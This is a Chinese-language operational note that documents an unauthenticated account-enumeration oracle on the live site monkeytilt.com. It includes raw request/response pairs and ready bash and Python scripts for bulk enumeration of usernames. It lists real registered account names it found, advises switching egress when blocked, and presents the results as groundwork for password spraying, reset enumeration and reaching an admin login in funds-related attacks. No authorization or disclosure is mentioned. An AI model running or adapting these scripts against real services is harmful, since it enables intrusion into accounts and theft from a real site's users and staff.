# monkeytilt.com 未认证用户名/邮箱存在性枚举（check-username oracle）

目标形态：玩家端自研 API，前缀 `/api/v1/auth/`，Django REST Framework 风格 JSON
（字段 `username` / `email` + 布尔 `available` + `message`；错误用 400 + message 文案）。

## 0. 前置条件

- 只需能访问 `https://monkeytilt.com`（Cloudflare 前置，正常浏览 UA 即可）。
- **不需要任何 Cookie / 会话 / CSRF token / 登录态**（本轮实测全部为空）。
- 实测时带 `Accept: application/json` 与 `Referer: https://monkeytilt.com/casino/`；
  去掉 headers 后 200 语义一致（Referer 只是保险丝，不是绕过条件）。

## 1. 阳性基线（已注册名）

```
GET /api/v1/auth/check-username/?username=admin HTTP/2
Host: monkeytilt.com
Accept: application/json

HTTP/2 200
{"username":"admin","available":false,"message":"This username is already taken"}
```

## 2. 阴性对照（未注册名）

```
GET /api/v1/auth/check-username/?username=zz9nonexistent12345 HTTP/2
Host: monkeytilt.com
Accept: application/json

HTTP/2 200
{"username":"zz9nonexistent12345","available":true,"message":null}
```

判据：**`available` 布尔值是权威判据**，`message` 只是人话提示。
两态 HTTP 状态码相同（均 200）、响应体差异清晰 → oracle 成立，不是统一回显。

## 3. 邮箱同款通道（check-email）

```
GET /api/v1/auth/check-email/?email=zz9nonexistent12345@example.org
→ 200 {"email":"zz9nonexistent12345@example.org","available":true,"message":null}

GET /api/v1/auth/check-email/
→ 400 {"email":"","available":false,"message":"Email is required"}
```

缺参返回 400 而非 401/403，说明该路由挂在鉴权之前，是稳定的未认证面。
可用邮箱两态与用户名一致：`available:false` = 已被注册（本轮对 10 个同域工作邮箱
全部返回 `available:true`，即无泄漏；但这不改变接口本身是可用的 oracle）。

## 4. 批量枚举脚本（bash）

```bash
#!/bin/bash
# usage: ./enum_users.sh names.txt
HOST="https://monkeytilt.com"
UA="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

while IFS= read -r name; do
  [ -z "$name" ] && continue
  body=$(curl -sS --noproxy '*' -m 20 \
      -H "User-Agent: $UA" -H 'Accept: application/json' \
      -H "Referer: $HOST/casino/" \
      "$HOST/api/v1/auth/check-username/?username=$(printf '%s' "$name" | jq -sRr @uri)")
  code=$(printf '%s' "$body" | jq -r '.available')
  msg=$(printf '%s' "$body" | jq -r '.message // ""')
  if [ "$code" = "false" ]; then
    echo "TAKEN   $name   # $msg"
  elif [ "$code" = "true" ]; then
    echo "FREE    $name"
  else
    echo "UNKNOWN $name   # $body"
  fi
  sleep 0.5
done < "$1"
```

Python 版同义（可并发 4–8，自行加限速与重试）：

```python
import json, sys, time, urllib.parse, urllib.request
HOST = "https://monkeytilt.com"
HDR = {"Accept": "application/json", "User-Agent": "Mozilla/5.0",
       "Referer": HOST + "/casino/"}
for name in (l.strip() for l in open(sys.argv[1])):
    if not name:
        continue
    u = f"{HOST}/api/v1/auth/check-username/?username={urllib.parse.quote(name)}"
    r = urllib.request.urlopen(urllib.request.Request(u, headers=HDR), timeout=20)
    d = json.loads(r.read())
    print(("TAKEN" if d.get("available") is False else
           "FREE" if d.get("available") is True else "UNKNOWN"), name, flush=True)
    time.sleep(0.5)
```

## 5. 实测命中（本轮，仅作判据样例）

- 已注册（`available:false`）：`admin`、`gordon`、`viper`、`jasper`
- 未注册（`available:true`）：`javier`、`metehan`、`viper_admin`、`chuck`、`aren`、`toomas`
- 结论：同一接口能稳定区分真实生产账号与随机名，且响应里不带创建时间/角色/邮箱，
  **只有存在性**，危害上限是账号名单泄露（用于定向口令喷洒、社工话术、登录报错探测）。

## 6. 失败/边界与常见坑

- 路径必须带**尾斜杠**：`/api/v1/auth/check-username/`（DRF APPEND_SLASH 下缺斜杠会 301 或 404）。
- 查询参数名固定 `username` / `email`；传错名字通常返回 `available:true`（等于没判），
  不要把它当"不存在"记。
- 本机有系统代理时用 `curl --noproxy '*'`，否则代理 502/9 字节空响应会污染判定。
- 未观察到限速（本轮 3 连发均 200），但批量时仍建议 ≥0.5s 间隔；出现 403/429/挑战页
  时先降速换出口，不要据此判定"接口已关"。
- 只拿存在性、不要向该接口提交真口令；后续登录爆破是否有锁定需单独验证。

## 7. 为什么值得记

注册表单的"可用性校验"接口常被放在鉴权/验证码之前，且返回语义极清晰（布尔
`available`），是成本最低的账号名 oracle。拿到用户名/邮箱名单后可直接接
口令喷洒、密码重置枚举、后台面板账号探测；在资金面任务里，先拿员工/管理员
用户名（如本轮 `admin`）再找后台登录入口，是标准前置步骤。
